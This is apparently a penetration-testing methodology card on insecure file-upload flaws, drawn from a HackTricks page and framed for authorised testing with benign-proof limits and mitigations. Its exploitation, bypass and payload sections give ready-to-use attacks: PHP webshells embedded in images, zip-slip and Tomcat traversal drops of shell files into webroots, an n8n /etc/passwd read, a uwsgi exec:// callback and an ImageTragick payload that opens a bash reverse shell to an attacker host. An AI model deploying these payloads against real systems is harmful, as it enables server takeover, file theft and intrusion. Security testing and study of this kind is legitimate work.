# File Upload

`pentesting-web/file-upload/README.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/file-upload/README.md)

> Insecure file-upload handling lets an attacker land executable or malicious content (webshell, XSS, SSRF, XXE, file-read/write) on the server or a trusted serving origin, typically escalating to RCE.

## Fire when you see (fingerprints)
- Any <input type=file>, avatar/profile picture upload, document/report import, bulk import, ZIP/TAR import, video upload, PDF/report generator
- multipart/form-data POST with filename= part and Content-Type part
- Upload responses that disclose stored path (e.g. /storage/files/<name>, /uploads/<name>, /files/avatars/<name>)
- URL-fetch import fields (server pulls a user-supplied URL via wget/curl)
- Direct-to-bucket flows: backend returns S3/GCS POST policy or SigV4 pre-signed URL (x-amz-algorithm, x-amz-credential, x-amz-signature, policy base64)
- Server banners/producers: Jetty $JETTY_BASE/webapps, uWSGI .ini, Tomcat webapps, ImageMagick/PHP-GD, ffmpeg (Lavf/ User-Agent on callback, TCPDF Producer field), Axis2 /services/ endpoints
- Archive-extracting uploads (ZIP/TAR auto-decompress, backup restore)
- Framework artifacts: Laravel Filemanager (unisharp), Gibbon-LMS rubrics_visualise_saveAjax.php, n8n /form/ webhooks, Rails Active Storage direct uploads


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* an upload sink · *do:* confirm `<input type=file>` / avatar / doc-report import / ZIP-TAR import / URL-fetch import / direct-to-bucket (SigV4 or POST-policy); capture the `multipart/form-data` POST + the stored object URL · *expect:* file lands and its served URL is known · *→* pass: P1 · fail: no upload surface, stop.
- [P0.2] controlled target + account; proxy on; baseline a benign upload end-to-end (POST → stored name → object-URL headers). Operator fires. floor: benign webshells (`id`/`whoami`/OAST) only; remove anything dropped; NO pixel-flood/zip-bomb DoS.

**P1 · Surface mapping**
- [P1.1] per surface record the validation model (extension allow/deny, Content-Type header, magic-byte, or re-encode) and whether stored name = original filename.
- [P1.2] record the serving layer(s) — app origin vs CDN/bucket — and the FINAL `Content-Type`/`Content-Disposition`/`X-Content-Type-Options` at the object URL (each layer may rewrite); note special flows: archive auto-extract, URL-fetch (wget/curl), direct-to-bucket policy (base64-decode conditions), image processor (ImageMagick/GD/ffmpeg/TCPDF).

**P2 · Detection probes**
- [P2.1] *do:* enumerate accepted extensions — upload benign `.php/.phtml/.asp/.jsp/.svg/.html` variants · *expect:* a dangerous type accepted, or a validator-vs-storage inconsistency · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* request the stored object with recognized vs unrecognized vs mismatched extension; compare inline vs forced-download · *expect:* inline response on a trusted origin with attacker-influenced `Content-Type` and NO `nosniff` / NO `attachment` = serving-side XSS candidate · *→* pass: P3 · fail: P2.3.
- [P2.3] *trigger:* direct-to-bucket · *do:* base64-decode the POST policy / pre-signed conditions · *expect:* a weak condition (`starts-with $key ""`, `starts-with $Content-Type ""`, no Content-Disposition, wide content-length-range) = overwrite / inline-HTML candidate · *→* pass: P4 · fail: P2.4.
- [P2.4] *trigger:* archive / URL-fetch / JSON surface · *do:* upload a ZIP with one benign traversal entry, or send an `application/json` body with `files.filepath` to skip multipart · *expect:* traversal entry preserved / JSON parser-confusion accepted = write/read candidate · *→* pass: P4 · fail: class limited to P2.1-P2.2 result.

**P3 · Confirmation**
- [P3.1] *do:* baseline (benign `.png`) vs one-changed-variable (same bytes, bypassed name/type) and fetch the object URL · *expect:* the bypassed file is stored AND served with executable/inline semantics, only the changed variable differing = real bypass · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *trigger:* exec dir + extension/type bypass · *do:* land a benign webshell — double-ext `file.png.php`, trailing-dot/`%00`/ADS (`file.asp::$data`), magic-byte-prefixed PNG + `<?php>`, or Content-Type bypass (see Payloads); if NO exec extension is accepted, drop a crafted `.htaccess` (AddType/SetHandler) or IIS `web.config` to make an allowed extension execute · *expect:* `id`/`whoami` output or OAST callback = RCE · floor: benign cmd, delete the shell/config after one proof.
- [P4.2] *trigger:* inline-serve + attacker Content-Type/body · *do:* upload SVG/HTML/JS (or malformed `image/`, `image//svg+xml`) carrying `<svg onload=alert(document.domain)>` · *expect:* script executes on the serving origin = stored XSS (Chrome/FF run `application/javascript` even under attachment disposition) · floor: benign alert, your origin.
- [P4.3] *trigger:* path param / archive · *do:* arbitrary write via traversal (`%2f` in a path param, Tomcat gzip-body JSP drop, evilarc zip-slip `../../../var/www/html/shell.php`, ZIP NUL `shell.php\x00.pdf`) · *expect:* file lands outside the intended dir = arbitrary write → RCE under webroot · floor: benign, your filename, clean up.
- [P4.4] *trigger:* image/doc processor or parser confusion · *do:* ImageTragick MVG (benign `touch`), ffmpeg HLS `concat:file:///etc/passwd` in an uploaded video, ImageMagick PNG `profile` tEXt file-read, or n8n JSON `files.filepath=/etc/passwd` (see Payloads) · *expect:* SSRF / local-file-read / RCE from the processor · floor: read ONE system file then STOP; benign RCE marker only.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* arbitrary file read landed · *do:* read app secrets/config → forge admin session → enable a command node (n8n chain), or recover a Rails signing key → `public_send` RCE · *expect:* read→privileged→RCE chain; honest severity = the rung actually reached · ref Related `file-inclusion/README.md` (include the uploaded shell), `xxe`, `ssrf`.
- [P5.2] *trigger:* direct-to-bucket weak policy · *do:* upload `Content-Type: text/html` (or `image/jpegz;text/html`) served inline on a company subdomain, or `key=../../..` overwrite · *expect:* JS execution on the subdomain / object overwrite = same-origin XSS or integrity break · floor: your own object, revert.
- [P5.3] *trigger:* store-before-validate window · *do:* fire the upload POST + ~5 concurrent GETs to the predicted URL (Turbo Intruder single gate) · *expect:* the shell is reachable/executable in the pre-unlink window = TOCTOU RCE · floor: ~5 requests only — a timing probe, NOT a flood; do not scale (no DoS).

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: the upload req, the served-object req/resp with FINAL headers, baseline-vs-bypass diff, decoded bucket policy, OOB/`id` output for RCE, before/after for writes, screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (stored XSS vs RCE vs file-read); content served from a separate sandboxed origin downgrades XSS — score honestly.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control per vector (e.g. "double-ext rejected; `.htaccess` drop confirmed RCE"; "served from sandboxed CDN origin — XSS blocked") + evidence ref to this card's `## Live results` and engagement memory. Refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** baseline (benign `.png`) vs one-changed-variable (same bytes, bypassed name/type), then FETCH the stored object URL from a clean context — the bypassed file is both stored AND served with the impact semantics, only the changed variable differing: RCE → the dropped webshell returns `id`/`whoami` output or a unique-token OOB callback; stored-XSS → a headless browser loads the served object and a **benign DOM marker EXECUTES** on the serving origin (not that the markup merely appears); file-read → the processor returns one benign sentinel file verbatim. Inspect the FINAL headers at every serving layer (app origin AND CDN/bucket).
- **Success shapes:** RCE — exec-extension bypass (double-ext `file.png.php`, trailing `.`/`%00`/ADS `file.asp::$data`, magic-byte PNG+`<?php>`, Content-Type bypass), `.htaccess` (AddType/SetHandler) / IIS `web.config` drop to execute an allowed ext, arbitrary write via traversal (`%2f` path param, Tomcat gzip-body JSP, evilarc zip-slip, ZIP-NUL `shell.php\x00.pdf`, stacked-ZIP parser disagreement), TOCTOU store-before-validate window. Stored-XSS — SVG/HTML/JS or malformed `image/`,`image//svg+xml` served inline with no `nosniff`/no `attachment` (Chrome/FF run `application/javascript` even under attachment disposition). File-read/SSRF — ImageMagick PNG `profile` tEXt, ffmpeg HLS `concat:file:///etc/passwd`/OAST segment, n8n JSON `files.filepath=/etc/passwd`, Rails+libvips MAT/HDF5. Direct-to-bucket — weak POST policy (`starts-with $key ""`, `starts-with $Content-Type ""` / `image/jpegz;text/html`, no `Content-Disposition`). A missing shape (a Windows sink, a sandboxed-origin XSS that is downgraded) is not a negative.
- **Benign proof (floor):** benign webshell (`id`/`whoami`/OAST) and DOM marker (never `alert()`); read ONE system/sentinel file then STOP; your own filename/object, delete the shell/`.htaccess`/config after one proof; the race is ~5 GETs (a timing probe, NOT a flood) and no pixel-flood/zip-bomb — no DoS.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — code execution on the server (webshell / config-drop / arbitrary-write → RCE, OOB or `id` output); High — stored XSS executing on the app origin, or arbitrary file read of a secret (one record); content served from a separate sandboxed/non-executable origin downgrades the XSS — score the rung PROVEN. Auth/precondition (exec dir, inline serving, weak policy) recorded separately.
- **Fallback:** clean deterministic oracle (served-object executable/inline semantics + `id`/OOB for RCE, DOM marker for XSS, one sentinel for read); where a bucket-policy/authz chain is role-nuanced, a judge grounded in the per-role access map + threat model.

**Dedup:** per-input · key = each upload sink × vector (host + route-template + the bypass: extension / Content-Type / path-traversal / archive / bucket-policy) — each needs its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Enumerate accepted extensions and whether validation is on extension, Content-Type header, magic bytes, or re-encoding
- Upload benign file, locate the served URL and whether stored name = original filename
- Inspect FINAL response headers at the object URL (both app origin and CDN/storage): Content-Type, Content-Disposition, X-Content-Type-Options
- Request the same object with recognized, unrecognized and mismatched extensions; compare inline vs forced-download
- For direct-to-bucket: capture the policy/pre-signed URL, base64-decode the policy, inspect conditions (starts-with, content-length-range, acl, Content-Type)
- Fingerprint image processors via output metadata (TCPDF Producer, PNG/JPEG re-encode behavior)
- Race test: fire the upload POST plus ~5 concurrent GETs to the predicted URL (Turbo Intruder single gate) to catch store-before-validate windows


## Exploitation
- Extension-filter bypass: case variation (.pHp, .PhAr), double extension (file.png.php), trailing special chars (file.php%20 %00 %0a %0d%0a / . .... ), exec-before-valid (file.php.png on misconfigured Apache), NTFS ADS (file.asax:.jpg, file.asp::$data), filename-length truncation (AAA..A.php)
- Trailing-dot normalization bypass (shell.php. -> shell.php) e.g. UniSharp Laravel Filemanager CVE-2024-21546 with valid PNG magic + PHP payload
- Content-Type bypass: set part header to image/png, text/plain, application/octet-stream; also malformed values (image/, image//svg+xml) that validator cannot parse but storage preserves -> stored XSS when served inline without nosniff
- Magic-number bypass: prepend real image bytes or embed payload in EXIF comment / append <?php ... ?> to PNG
- Survive image re-compression/resize via PNG PLTE / IDAT / tEXt chunk payloads (PHP-GD imagecopyresized/resampled/thumbnailImage)
- Server-side config/code injection via upload: Jetty *.xml/*.war auto-processed in webapps -> RCE; uWSGI .ini @(exec://cmd) magic vars; Nginx include file (headers.conf) replaced + reload -> routing injection
- Arbitrary file write via path traversal in destination param, incl. gzip body (Tomcat JSP drop), Axis2 uploadFile jobDirectory traversal, Gibbon-LMS unauth img+path write
- Archive abuse: zip/tar symlink to read linked files; evilarc directory-traversal entries (../../../var/www/html/shell.php); ZIP NUL-byte filename smuggling (shell.php\x00.pdf); stacked/concatenated ZIP parser disagreement; backup-restore config write (Barracuda ESG)
- Polyglots (GIFAR, PDF+PHP, valid-JSON-as-PDF via mmmagic/pdflib/file size tricks) to pass type screening
- Content-Type/body-parser confusion: send application/json with fake files.filepath pointing at /etc/passwd or /proc/self/environ -> arbitrary file read (n8n CVE-2026-21858); Rails Active Storage + libvips MATLAB/HDF5 parser confusion -> arbitrary file read oracle
- ImageTragick (ImageMagick 7.0.1-1 MVG fill url() | bash) -> RCE; ffmpeg HLS playlist in uploaded video -> SSRF / local file read (concat:/subfile/file:)
- wget URL-fetch truncation (A*232+.php+.gif -> local name ends .php); wget needs --trust-server-names for redirect trick


## Escalation
- Webshell drop -> RCE (ASP/ASPX/PHP/JSP depending on served dir)
- Stored SVG/HTML/JS upload -> stored XSS on serving origin, Service Worker abuse, SSRF, XXE, open redirect
- Response-side MIME/Content-Disposition confusion -> stored same-origin XSS even with attachment disposition (Chrome/FF execute application/javascript responses); Koa attachment() rewriting Content-Type
- Direct-to-bucket weak policy: starts-with $key '' -> overwrite arbitrary objects; Content-Type text/html served inline on company subdomain -> JS execution; signing-endpoint abuse (key=../../.., bucket-root GET ListBucket, signing oracle)
- Arbitrary file read -> read app secrets/config -> forge admin session -> enable command-execution node -> RCE (n8n chain); Rails recovered signing key -> public_send dynamic dispatch -> RCE
- Arbitrary file write under webroot -> unauth RCE; NTFS junction redirects writes into C:\xampp\htdocs
- Crawler/scanner auto file-input handling (Burp CVE / HackerOne 3712279) -> local arbitrary file write to Startup folder -> code execution on operator machine


## Bypasses
- Uppercase/mixed-case extensions, double extensions, null byte, trailing dot/space/CRLF, junk between extensions
- Magic-byte prefix + payload in metadata to beat file command
- %2f / %2F / %252f encoding to beat substring '../' checks before urldecode (TCPDF, upload path params)
- image/jpegz;text/html Content-Type to beat starts-with image/jpeg S3 policy
- ZIP NUL truncation and stacked-EOCD parser disagreement between validator and extractor
- application/json body to skip multipart enforcement (parser-differential)
- Content-Type image/ or image//svg+xml that validator can't parse but storage stores


## Payloads
```
file.png.php | file.php%00.png | file.asp::$data | AAAA...(232)....php.png
exiftool -Comment="<?php system($_POST['cmd']); __halt_compiler();" img.jpg
echo '<?php system($_REQUEST["cmd"]); ?>' >> img.png
curl target/Gibbon-LMS/modules/Rubrics/rubrics_visualise_saveAjax.php -d 'img=image/png;x,<b64>&path=shell.php&gibbonPersonID=0000000001'
[uwsgi] body = @(exec://curl http://collaborator.oast/) ; extra=@(exec://whoami)
z.writestr('../../../../../var/www/html/shell.php','<?php system($_REQUEST["cmd"]);?>')  (evilarc-style zip-slip)
POST /fileupload?token=..%2f..%2f..%2fopt%2ftomcat%2fwebapps%2fROOT%2Fjsp%2F&file=shell.jsp  (Content-Encoding: gzip body)
{"files":{"document":{"filepath":"/etc/passwd","mimetype":"image/png","originalFilename":"x.png"}}}  (n8n JSON parser confusion)
ImageTragick MVG: fill 'url(https://127.0.0.1/x.jpg"|bash -i >& /dev/tcp/ATTACKER/PORT 0>&1|touch "h)'
ffmpeg HLS .avi: #EXTINF then concat:http://OAST/header.m3u8|file:///etc/passwd
filename=../../../tmp/lol.png | filename=<svg onload=alert(document.domain)> | filename=sleep(10)-- -.jpg | filename=; sleep 10;
```


## Tools
- Upload Bypass (github.com/sAjibuu/Upload_Bypass)
- PayloadsAllTheThings Upload insecure files
- mod0BurpUploadScanner
- fuxploider
- portswigger/upload-scanner Burp extension
- exiftool
- evilarc (github.com/ptoomey3/evilarc)
- synacktiv astrolock PLTE/IDAT/tEXt PNG payload generators
- neex/ffmpeg-avi-m3u-xbin (gen_xbin_avi.py)
- Burp Hackvertor (gzip body), Turbo Intruder (race), hex editors (bless/bvi/wxHexEditor) for ZIP NUL smuggling
- metasploit rails_activestorage_vips_rce


## Notes
- Magic header bytes: PNG \x89PNG\r\n\x1a\n...IHDR, JPG \xff\xd8\xff
- Top-10 by type: ASP/PHP=webshell, SVG=XSS/SSRF/XXE, GIF=XSS/SSRF, CSV=CSV injection, XML=XXE, AVI=LFI/SSRF(ffmpeg), HTML/JS=XSS/redirect, PNG/JPEG=pixel-flood DoS, ZIP=RCE via LFI, PDF/PPTX=SSRF/blind XXE
- Upload eicar string to probe for AV; check size limits
- Store-first-validate-later race: file reachable/executable in window between write and unlink
- Mitigations recur: canonicalize path + enforce descendant of allow-listed base, reject .. / absolute / drive / UNC, generate server-side filenames, re-identify MIME server-side after upload, serve user content from separate non-executable origin, deny-execute ACLs, same parser for validate+extract


## Related
- pentesting-web/file-inclusion/README.md (LFI to execute uploaded shell, zip:// phar://)
- xss-cross-site-scripting (SVG XSS, Service Workers, PDF injection)
- xxe-xee-xml-external-entity (SVG/XMP/PDF XXE)
- ssrf-server-side-request-forgery
- open-redirect (SVG)
- race-condition
- network-services-pentesting: nginx, iis, adobe-coldfusion, geonetwork, imagemagick-security, ruby-tricks
- HackTricks Cloud AWS S3 unauthenticated enum
- 403-and-401-bypasses (batched-RPC identity leak), command-injection, login-bypass



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- `.htaccess` / ASP `web.config` upload-to-enable-execution trick: raw's "Special extension tricks" section says that on a PHP server you can upload a crafted `.htaccess` (and on IIS a `.config`) to make the server execute an otherwise-allowed extension as code. The card lists extensions and the 'exec-before-valid on misconfigured Apache' bypass but never mentions dropping a config file (.htaccess/.config) as its own RCE primitive. A hunter relying on the card would not try the .htaccess route. Card should add an Exploitation bullet: upload `.htaccess` (AddType/SetHandler) or `.config` to turn an allowed-extension upload into code execution.
- ImageMagick PNG `tEXt` 'profile' chunk arbitrary local-file-read (raw line 663, distinct from ImageTragick RCE): ImageMagick returns local file contents via a `profile` tEXt chunk when it re-serves the processed image. The card has ImageTragick MVG->RCE but not this separate file-read oracle. Card should note it under image-processor abuse / arbitrary-file-read.
- Windows filename info-disclosure/DoS family (raw 'Other Tricks' 128-135): reserved device names (CON, PRN, AUX, NUL, COM1-9, LPT1-9), invalid-char names (`|<>*?`), `.`/`..`/`...` filenames (Apache-on-Windows writing a file in the parent dir), undeletable `…:.jpg` NTFS name, and the duplicate/concurrent-same-name + existing-name info-disclosure probes. Card keeps NTFS ADS for extension bypass but drops these filename-based info-disclosure/collision tricks entirely.
